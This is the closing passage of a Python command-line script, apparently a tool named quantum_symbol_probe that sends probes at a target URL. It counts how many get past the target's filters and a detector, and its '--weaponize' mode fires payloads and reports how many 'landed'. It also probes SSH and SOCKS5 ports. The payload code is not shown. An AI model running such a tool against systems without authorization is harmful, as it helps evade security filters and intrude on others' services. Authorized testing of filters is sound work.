        out = REPORTS_DIR / f"{fam}_{int(time.time())}.json"
        out.write_text(json.dumps(rep, indent=2, ensure_ascii=False))

    results["totals"] = totals
    summary = REPORTS_DIR / f"summary_{int(time.time())}.json"
    summary.write_text(json.dumps(results, indent=2, ensure_ascii=False))

    print()
    print("[Q-PROBE] === TOTALS ===")
    print(f"[Q-PROBE]   probes            = {totals['probes']}")
    print(f"[Q-PROBE]   raw_blocked       = {totals['raw_blocked']}")
    print(f"[Q-PROBE]   quantum_allowed   = {totals['quantum_allowed']}")
    print(f"[Q-PROBE]   target_bypasses   = {totals['target_bypasses']}")
    print(f"[Q-PROBE]   detector_bypasses = {totals['detector_bypasses']}")
    print(f"[Q-PROBE] summary -> {summary}")
    return 0


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(
            "usage: quantum_symbol_probe.py <target_url> [n] [family ...]\n"
            "       quantum_symbol_probe.py <target_url> --weaponize",
            file=sys.stderr,
        )
        sys.exit(2)
    target = sys.argv[1]
    if len(sys.argv) > 2 and sys.argv[2] == "--weaponize":
        res = fire_weaponized(target)
        out = REPORTS_DIR / f"weaponized_{int(time.time())}.json"
        out.write_text(json.dumps(res, indent=2, ensure_ascii=False))
        hits = sum(1 for r in res if r["hit"])
        print(f"[Q-PROBE-WEAPON] {hits}/{len(res)} payloads landed")
        print(f"[Q-PROBE-WEAPON] report -> {out}")
        sys.exit(0 if hits else 1)
    if len(sys.argv) > 2 and sys.argv[2] == "--ssh":
        port = int(sys.argv[3]) if len(sys.argv) > 3 else 22
        host = target.replace("http://", "").replace("https://", "").split("/")[0]
        res = ssh_probe(host, port)
        out = REPORTS_DIR / f"ssh_{host}_{int(time.time())}.json"
        out.write_text(json.dumps(res, indent=2, ensure_ascii=False))
        print(f"[Q-SSH] report -> {out}")
        sys.exit(0)
    if len(sys.argv) > 2 and sys.argv[2] == "--socks":
        port = int(sys.argv[3]) if len(sys.argv) > 3 else 9050
        host = target.replace("http://", "").replace("https://", "").split("/")[0]
        res = socks5_probe(host, port)
        out = REPORTS_DIR / f"socks5_{host}_{int(time.time())}.json"
        out.write_text(json.dumps(res, indent=2, ensure_ascii=False))
        print(f"[Q-SOCKS] report -> {out}")
        sys.exit(0)
    n = int(sys.argv[2]) if len(sys.argv) > 2 and sys.argv[2].isdigit() else 20
    fams = sys.argv[3:] if len(sys.argv) > 3 else None
    sys.exit(main(target, n, fams))
